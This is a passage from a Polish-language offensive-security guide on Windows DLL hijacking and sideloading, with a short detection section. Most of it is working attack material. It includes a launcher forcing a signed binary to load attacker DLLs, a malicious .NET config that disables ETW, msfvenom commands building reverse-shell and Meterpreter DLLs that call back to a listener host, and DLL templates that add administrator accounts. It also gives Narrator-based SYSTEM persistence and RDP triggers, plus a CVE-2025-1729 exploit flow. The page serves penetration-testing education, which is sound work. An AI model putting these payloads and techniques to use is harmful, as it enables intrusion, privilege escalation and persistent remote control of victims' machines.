    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Przykład użycia w praktyce
- Umieść złośliwą bibliotekę xmllite.dll (eksportującą wymagane funkcje lub przekazującą wywołania do prawdziwej biblioteki) w katalogu wskazanym przez DllPath.
- Uruchom podpisany plik binarny, o którym wiadomo, że wyszukuje xmllite.dll po nazwie, używając powyższej techniki. Moduł ładujący odnajdzie import za pośrednictwem podanej wartości DllPath i załaduje bocznie Twoją bibliotekę DLL.

Zaobserwowano, że technika ta jest wykorzystywana w rzeczywistych atakach do realizacji wieloetapowych łańcuchów ładowania bocznego: początkowy program uruchamiający umieszcza pomocniczą bibliotekę DLL, która następnie uruchamia podpisany przez Microsoft, podatny na przejęcie kontroli plik binarny z niestandardową wartością DllPath, aby wymusić załadowanie biblioteki DLL atakującego z katalogu stagingowego.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>Przejęcie kontroli nad .NET AppDomainManager za pośrednictwem `.exe.config`

W przypadku obiektów docelowych **.NET Framework** ładowanie boczne można przeprowadzić **przed `Main()`** , bez modyfikowania pamięci, wykorzystując sąsiadujący z aplikacją plik **`.exe.config`** . Zamiast polegać wyłącznie na kolejności wyszukiwania bibliotek DLL Win32, atakujący umieszcza legalny plik EXE platformy .NET obok złośliwego pliku konfiguracyjnego i jednego lub większej liczby kontrolowanych przez siebie zestawów.

Jak działa łańcuch:<sup>[[15]](#references)[[22]](#references)</sup>
1. Uruchamia się plik EXE hosta, a **CLR odczytuje `<exe>.config`**.
2. Konfiguracja ustawia **`<appDomainManagerAssembly>`** i **`<appDomainManagerType>`** , dzięki czemu środowisko uruchomieniowe tworzy kontrolowany przez atakującego obiekt `AppDomainManager`.
3. Złośliwy menedżer uzyskuje **możliwość wykonania kodu przed `Main()`** wewnątrz zaufanego procesu hosta.
4. Ta sama konfiguracja może wymusić pierwszeństwo lokalnych zestawów podczas rozpoznawania (na przykład `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) i osłabić weryfikację/telemetrię środowiska uruchomieniowego bez łatania w pamięci.

Schemat charakterystyczny dla kampanii (dokładne zagnieżdżenie może się różnić w zależności od dyrektywy / wersji CLR):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Dlaczego to przydatne:
- **`<probing privatePath="."/>`** utrzymuje rozpoznawanie zestawów w katalogu aplikacji, zmieniając ten folder w przewidywalne miejsce do sideloadingu.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** przenoszą wykonanie do kodu atakującego podczas inicjalizacji CLR, zanim uruchomi się logika legalnej aplikacji.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** może umożliwić aplikacji z pełnym zaufaniem załadowanie niepodpisanych lub zmodyfikowanych zestawów bez błędu weryfikacji silnej nazwy.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** zapobiega przekierowaniom zasad wydawcy do nowszych zestawów.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** zwiększa deterministyczność wyboru środowiska uruchomieniowego.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** jest szczególnie interesujące, ponieważ **CLR wyłącza widoczność własnych zdarzeń ETW** za pomocą konfiguracji, zamiast gdy implant modyfikuje w pamięci `EtwEventWrite`.

Schemat operacyjny obserwowany w ostatnich kampaniach:
- Etap 1: umieszcza `setup.exe`, `setup.exe.config` i lokalne zestawy.
- Etap 2: kopiuje je do wiarygodnie wyglądającego folderu **aktualizacji w AppData** , zmienia nazwę hosta na coś w rodzaju `update.exe` i uruchamia go ponownie za pomocą **zaplanowanego zadania**.
- Etap 3: weryfikuje kontekst wykonania (na przykład oczekiwany proces nadrzędny `svchost.exe` z Harmonogramu zadań) przed załadowaniem końcowego pliku DLL/eksportu RAT.

Pomysły na wyszukiwanie:
- Podpisane lub w inny sposób legalne **pliki wykonywalne .NET** uruchamiane z podejrzanymi sąsiadującymi plikami **`.config`** w lokalizacjach zapisywalnych przez użytkownika.
- Pliki `.config` zawierające **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** lub **`etwEnable enabled="false"`**.
- Zaplanowane zadania ponownie uruchamiające pliki binarne aktualizacji o zmienionych nazwach z lokalizacji **`%LOCALAPPDATA%`** lub katalogów `\bin\update\` przypisanych do aplikacji.
- Łańcuchy procesów nadrzędnych/potomnych, w których zaplanowane zadanie uruchamia zaufany host .NET, który natychmiast ładuje zestawy spoza pakietu dostawcy z własnego katalogu.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Wyjątki dotyczące kolejności wyszukiwania bibliotek DLL opisane w dokumentacji Windows

W dokumentacji systemu Windows opisano pewne wyjątki od standardowej kolejności wyszukiwania bibliotek DLL:

- Gdy napotkany zostanie **plik DLL o takiej samej nazwie jak już załadowany do pamięci** , system pomija zwykłe wyszukiwanie. Zamiast tego sprawdza przekierowanie i manifest, a następnie domyślnie używa biblioteki DLL znajdującej się już w pamięci. **W takiej sytuacji system nie wyszukuje biblioteki DLL**.
- Jeśli dana biblioteka DLL jest rozpoznawana jako **znana biblioteka DLL** w bieżącej wersji systemu Windows, system użyje jej znanej wersji wraz ze wszystkimi zależnymi od niej bibliotekami DLL, **pomijając proces wyszukiwania**. Klucz rejestru **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** zawiera listę tych znanych bibliotek DLL.
- Jeśli **biblioteka DLL ma zależności**, wyszukiwanie tych zależnych bibliotek DLL odbywa się tak, jakby wskazywano je wyłącznie za pomocą ich **nazw modułów**, niezależnie od tego, czy początkową bibliotekę DLL zidentyfikowano za pomocą pełnej ścieżki.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Podnoszenie uprawnień

**Wymagania**:

- Zidentyfikuj proces działający lub mający działać z **innymi uprawnieniami** (ruch poziomy lub boczny), któremu **brakuje biblioteki DLL**.
- Upewnij się, że masz **uprawnienia do zapisu** w dowolnym **katalogu** , w którym będzie **wyszukiwana** **biblioteka DLL**. Może to być katalog pliku wykonywalnego lub katalog znajdujący się w ścieżce systemowej.

Domyślnie takie warunki wstępne występują rzadko: plikom wykonywalnym działającym z podwyższonymi uprawnieniami zwykle nie brakuje zależnych bibliotek DLL, a zwykli użytkownicy zazwyczaj nie mogą zapisywać w katalogach ścieżki wyszukiwania systemu. Nieprawidłowo skonfigurowane środowiska mogą jednak spełniać oba te warunki.\
Jeśli wymagania są spełnione, sprawdź projekt [UACME](https://github.com/hfiref0x/UACME). Choć jego głównym celem jest obejście UAC, zawiera on przykłady koncepcji (PoC) przejęcia bibliotek DLL dla określonych wersji systemu Windows, które często można dostosować do znalezionego katalogu z prawem zapisu.

Pamiętaj, że możesz **sprawdzić uprawnienia do folderu** , wykonując:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

Oraz **sprawdzić uprawnienia do wszystkich folderów w PATH**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Możesz też sprawdzić importy pliku wykonywalnego i eksporty biblioteki DLL za pomocą:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Pełny przewodnik dotyczący tego, jak **wykorzystać przejęcie biblioteki DLL do podniesienia uprawnień** , mając uprawnienia do zapisu w **folderze ścieżki systemowej** , znajdziesz tutaj:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Narzędzia automatyczne

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)sprawdzi, czy masz uprawnienia do zapisu w którymkolwiek folderze w systemowej ścieżce PATH.\
Inne przydatne narzędzia automatyczne do wykrywania tej podatności to **funkcje PowerSploit**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ i _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Przykład

Jeśli znajdziesz podatny scenariusz, jedną z najważniejszych rzeczy potrzebnych do jego skutecznego wykorzystania będzie **utworzenie biblioteki DLL eksportującej co najmniej wszystkie funkcje, które plik wykonywalny będzie z niej importował**. Warto też pamiętać, że przejęcie biblioteki DLL przydaje się do [podniesienia poziomu integralności ze średniego do wysokiego **(z pominięciem UAC)**](../../authentication-credentials-uac-and-efs/index.html#uac) lub z[ **wysokiego poziomu integralności do SYSTEM**](../index.html#from-high-integrity-to-system). Przykład **tego, jak utworzyć prawidłową bibliotekę DLL**, znajdziesz w tym opracowaniu poświęconym przejęciu bibliotek DLL w celu uruchamiania kodu: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows).\
Ponadto w **następnej sekcji** znajdziesz podstawowe **przykładowe kody DLL** , które mogą posłużyć jako **szablony** lub do utworzenia **DLL z eksportowanymi niewymaganymi funkcjami**.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Tworzenie i kompilowanie bibliotek DLL**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**Proxy DLL**

Zasadniczo **proxy DLL** to biblioteka DLL zdolna do **wykonania złośliwego kodu po załadowaniu** , a jednocześnie do **udostępniania** i **działania** zgodnie z **oczekiwaniami** przez **przekazywanie wszystkich wywołań do prawdziwej biblioteki**.

Za pomocą narzędzia [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) lub [**Spartacus**](https://github.com/Accenture/Spartacus) możesz **wskazać plik wykonywalny i wybrać bibliotekę** , którą chcesz poddać proxowaniu, a następnie **wygenerować bibliotekę DLL proxy** , albo **wskazać bibliotekę DLL** i **wygenerować bibliotekę DLL proxy**.

### **Meterpreter**

**Uzyskaj powłokę zwrotną (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Uzyskaj sesję Meterpretera (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Utwórz użytkownika (x86; nie znalazłem wersji x64):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Własny

W wielu przypadkach kompilowana biblioteka DLL musi **eksportować każdą funkcję importowaną przez proces ofiary**. Jeśli brakuje wymaganego eksportu, plik binarny nie może go rozwiązać i exploit kończy się niepowodzeniem.

<details>
<summary>Szablon biblioteki DLL w C (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Przykład biblioteki DLL w C++ z tworzeniem użytkownika</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>Alternatywna biblioteka DLL w C z procedurą obsługi wątku</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>Biblioteka DLL NativeAOT z inicjalizacją wyzwalaną eksportem

Samodzielna **biblioteka współdzielona .NET NativeAOT** może posłużyć jako umieszczona natywna biblioteka DLL bez implementowania jawnego `DllMain`. Eksportuj statyczne metody C# za pomocą `[UnmanagedCallersOnly(EntryPoint = "...")]`; gdy host natywny wywoła jeden z tych punktów wejścia wygenerowanych przez kompilator, NativeAOT inicjalizuje moduł, a metoda `[ModuleInitializer]` uruchamia się przed wykonaniem eksportowanego kodu C#. Wynik nie wymaga osobno zainstalowanego środowiska uruchomieniowego .NET.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

Biblioteka DLL nadal musi zawierać **nazwy eksportów i sygnatury zgodne z ABI** , których faktycznie używa wybrany host. Minimalne funkcje zastępcze mogą wystarczyć do wyzwolenia inicjalizacji, ale brakujące eksporty mogą uniemożliwić załadowanie, a nieprawidłowa sygnatura może uszkodzić wywołanie. Wylicz importy hosta i zweryfikuj wynik poleceniem `dumpbin /exports payload.dll`, zanim zmienisz nazwę pliku wyjściowego na nazwę zależności oczekiwaną przez hosta.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>Minimalna eksportowana biblioteka DLL NativeAOT</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Skonfiguruj projekt jako samodzielną natywną bibliotekę współdzieloną systemu Windows:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Umieść przemianowaną bibliotekę DLL obok skopiowanego, podatnego pliku wykonywalnego i uruchom program hosta, korzystając ze ścieżki kodu wywołującej zgodny eksport. To podejście z inicjalizatorem pozwala uniknąć umieszczania złożonych operacji bezpośrednio w `DllMain`, ale warunki wstępne sideloadingu pozostają bez zmian: program ładujący musi rozpoznać zależność po nazwie i wybrać katalog aplikacji, a ponadto nie może wcześniej zaspokoić zależności przez KnownDLLs, już załadowany moduł, przekierowanie SxS ani ograniczone flagi `LOAD_LIBRARY_SEARCH_*`.<sup>[[26]](#references)[[30]](#references)</sup>

Konwencjonalne szablony natywne opisano w sekcji [Ładunki Windows w języku C](../windows-c-payloads.md). Pierwszy etap załadowany przez sideloading może następnie przeprowadzić [wydrążanie procesu](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe), ale jest to odrębna technika wstrzykiwania, a nie element rozpoznawania biblioteki DLL.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Wykrywanie: ładowanie bibliotek podszywających się pod pliki DLL

Elastic Defend 9.5.0 wzbogaca zdarzenie ładowania biblioteki o `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"`, gdy załadowany plik nie jest podpisany przez firmę Microsoft, a jego nazwa koliduje z buforowanym przez Elastic wykazem nazw bibliotek DLL systemu Windows. Dzięki temu analiza wykazu nazw plików, lokalizacji systemowej i podpisu odbywa się w czujniku punktu końcowego, więc podstawowe zapytanie EQL można uprościć do:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Traktuj to wzbogacenie jako wartościowy punkt wyjścia do dalszej analizy, a nie jako samodzielny dowód. Pewność wzrasta, gdy podpisany plik hosta ładuje bibliotekę DLL z własnego katalogu **zapisywalnego przez użytkownika** , biblioteka DLL jest niepodpisana lub niezaufana, a `dll.Ext.relative_file_creation_time` wskazuje, że utworzono ją krótko przed załadowaniem. Ogranicz wykluczenia do dokładnego zestawu: wydawca + proces hosta + ścieżka instalacji; nie wykluczaj globalnie kolidującej nazwy biblioteki DLL, ponieważ legalne instalatory i aplikacje mogą zawierać prywatne biblioteki o nazwach przypominających systemowe.<sup>[[26]](#references)</sup>

Na czujnikach bez tego wzbogacenia przybliż wykrywanie, korelując kolidującą nazwę biblioteki DLL z ładowaniem ze ścieżki spoza katalogu systemowego, brakiem zaufanego podpisu firmy Microsoft oraz krótkim odstępem między utworzeniem pliku a jego załadowaniem. Wymaga to aktualizowanego wykazu nazw bibliotek DLL oraz precyzyjnych wykluczeń dla `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` i innych zatwierdzonych ścieżek wdrażania.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Studium przypadku: przejęcie lokalizacyjnej biblioteki DLL Narratora OneCore TTS (ułatwienia dostępu/technologie asystujące)

Narrator.exe w systemie Windows nadal podczas uruchamiania sprawdza przewidywalną, zależną od języka lokalizacyjną bibliotekę DLL, którą można przejąć, aby uzyskać dowolne wykonanie kodu i utrwalić obecność w systemie.<sup>[[7]](#references)</sup>

Najważniejsze informacje
- Ścieżka sprawdzana w aktualnych kompilacjach: `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Ścieżka ze starszych kompilacji: `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Jeśli w ścieżce OneCore znajduje się zapisywalna biblioteka DLL kontrolowana przez atakującego, zostaje ona załadowana i wykonywane jest `DllMain(DLL_PROCESS_ATTACH)`. Eksporty nie są wymagane.

Wykrywanie za pomocą Procmon
- Filtr: `Process Name is Narrator.exe` oraz `Operation is Load Image` lub `CreateFile`.
- Uruchom Narratora i obserwuj próbę załadowania podanej wyżej ścieżki.

Minimalna biblioteka DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

Cisza operacyjna
- Proste przejęcie będzie odtwarzać dźwięk/podświetlać interfejs użytkownika. Aby działać po cichu, przy dołączaniu wylicz wątki Narratora, otwórz główny wątek (`OpenThread(THREAD_SUSPEND_RESUME)`) i `SuspendThread`; kontynuuj działanie we własnym wątku. Pełny kod znajdziesz w PoC.<sup>[[8]](#references)</sup>

Wyzwalanie i utrzymywanie dostępu za pomocą konfiguracji Ułatwień dostępu
- Kontekst użytkownika (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Powyższa konfiguracja sprawia, że uruchomienie Narratora ładuje umieszczoną bibliotekę DLL. Na bezpiecznym pulpicie (ekranie logowania) naciśnij CTRL+WIN+ENTER, aby uruchomić Narratora; Twoja biblioteka DLL zostanie wykonana jako SYSTEM na bezpiecznym pulpicie.

Wywołanie wykonania kodu jako SYSTEM przez RDP (ruch boczny)
- Zezwól na klasyczną warstwę zabezpieczeń RDP: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Połącz się z hostem przez RDP, a na ekranie logowania naciśnij CTRL+WIN+ENTER, aby uruchomić Narratora; Twoja biblioteka DLL zostanie wykonana jako SYSTEM na bezpiecznym pulpicie.
- Wykonywanie kończy się po zamknięciu sesji RDP — szybko wstrzyknij kod lub przenieś proces.

Dostępność we własnym zakresie (BYOA)
- Możesz sklonować wpis rejestru wbudowanego narzędzia ułatwień dostępu (AT), np. CursorIndicator, zmienić go tak, aby wskazywał dowolny plik binarny/bibliotekę DLL, zaimportować go, a następnie ustawić `configuration` na nazwę tego narzędzia AT. Umożliwia to uruchamianie dowolnego kodu za pośrednictwem środowiska Ułatwień dostępu.

Uwagi
- Zapis w `%windir%\System32` i zmiana wartości HKLM wymagają uprawnień administratora.
- Cała logika ładunku może znajdować się w `DLL_PROCESS_ATTACH`; nie są potrzebne żadne funkcje eksportowane.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Analiza przypadku: CVE-2025-1729 — eskalacja uprawnień za pomocą TPQMAssistant.exe

Ten przypadek pokazuje **przejęcie biblioteki DLL Phantom** w aplikacji Lenovo TrackPoint Quick Menu (`TPQMAssistant.exe`), zarejestrowane jako **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Szczegóły podatności

- **Składnik**: `TPQMAssistant.exe` znajdujący się w `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Zaplanowane zadanie**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` uruchamia się codziennie o 9:30 w kontekście zalogowanego użytkownika.
- **Uprawnienia do katalogu**: zapis może wykonywać `CREATOR OWNER`, co pozwala użytkownikom lokalnym umieszczać w nim dowolne pliki.
- **Zachowanie podczas wyszukiwania bibliotek DLL**: próbuje najpierw załadować `hostfxr.dll` z katalogu roboczego, a jeśli pliku brakuje, zapisuje w dzienniku „NAME NOT FOUND”, co wskazuje, że wyszukiwanie rozpoczyna się od katalogu lokalnego.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Implementacja exploita

Atakujący może umieścić złośliwy plik zastępczy `hostfxr.dll` w tym samym katalogu i wykorzystać brak biblioteki DLL, aby wykonać kod w kontekście użytkownika:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Przebieg ataku

1. Jako zwykły użytkownik umieść `hostfxr.dll` w `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Poczekaj, aż zaplanowane zadanie uruchomi się o 9:30 w kontekście bieżącego użytkownika.
3. Jeśli w chwili wykonania zadania zalogowany jest administrator, złośliwa biblioteka DLL uruchomi się w sesji administratora z poziomem integralności średnim.
4. Połącz standardowe techniki obejścia UAC, aby podnieść uprawnienia z poziomu integralności średniego do uprawnień SYSTEM.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Studium przypadku: dropper MSI z CustomAction + sideloading biblioteki DLL za pośrednictwem podpisanego hosta (wsc_proxy.exe)

Cyberprzestępcy często łączą droppery oparte na MSI z sideloadingiem bibliotek DLL, aby uruchamiać ładunki w ramach zaufanego, podpisanego procesu.<sup>[[10]](#references)</sup>

Przegląd łańcucha
- Użytkownik pobiera plik MSI. Podczas instalacji z interfejsem graficznym CustomAction uruchamia się po cichu (np. LaunchApplication lub akcja VBScript), odtwarzając kolejny etap z osadzonych zasobów.
- Dropper zapisuje legalny, podpisany plik EXE i złośliwą bibliotekę DLL w tym samym katalogu (przykładowa para: podpisany przez Avast plik wsc_proxy.exe + kontrolowany przez atakującego plik wsc.dll).
- Po uruchomieniu podpisanego pliku EXE kolejność wyszukiwania bibliotek DLL w systemie Windows powoduje, że najpierw z katalogu roboczego ładowany jest plik wsc.dll, który wykonuje kod atakującego w ramach podpisanego procesu nadrzędnego (ATT&CK T1574.001).

Analiza MSI (na co zwrócić uwagę)
- Tabela CustomAction:
  - Szukaj wpisów uruchamiających pliki wykonywalne lub VBScript. Przykładowy podejrzany schemat: LaunchApplication uruchamiający osadzony plik w tle.
  - W programie Orca (Microsoft Orca.exe) sprawdź tabele CustomAction, InstallExecuteSequence i Binary.
- Osadzone lub podzielone ładunki w pliku CAB MSI:
  - Wyodrębnianie administracyjne: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Możesz też użyć lessmsi: lessmsi x package.msi C:\out
  - Szukaj wielu małych fragmentów, które są łączone i odszyfrowywane przez CustomAction w VBScript. Typowy przebieg:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Praktyczny sideloading z użyciem wsc_proxy.exe
- Umieść te dwa pliki w tym samym folderze:
  - wsc_proxy.exe: legalny, podpisany plik hosta (Avast). Proces próbuje załadować bibliotekę wsc.dll z katalogu, w którym się znajduje.
  - wsc.dll: biblioteka DLL atakującego. Jeśli nie są wymagane konkretne eksporty, wystarczy DllMain; w przeciwnym razie utwórz bibliotekę proxy DLL i przekieruj wymagane eksporty do oryginalnej biblioteki, uruchamiając jednocześnie ładunek w DllMain.
- Zbuduj minimalny ładunek biblioteki DLL:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Jeśli wymagane są eksporty, użyj frameworka proxy (np. DLLirant/Spartacus), aby wygenerować bibliotekę DLL przekierowującą wywołania, która uruchamia również ładunek.

- Ta technika opiera się na rozwiązywaniu nazw bibliotek DLL przez plik binarny hosta. Jeśli host używa ścieżek bezwzględnych lub bezpiecznych flag ładowania (np. LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), przejęcie może się nie powieść.
- KnownDLLs, SxS i przekazywane eksporty mogą wpływać na kolejność pierwszeństwa i należy je uwzględnić przy wyborze pliku binarnego hosta oraz zestawu eksportów.

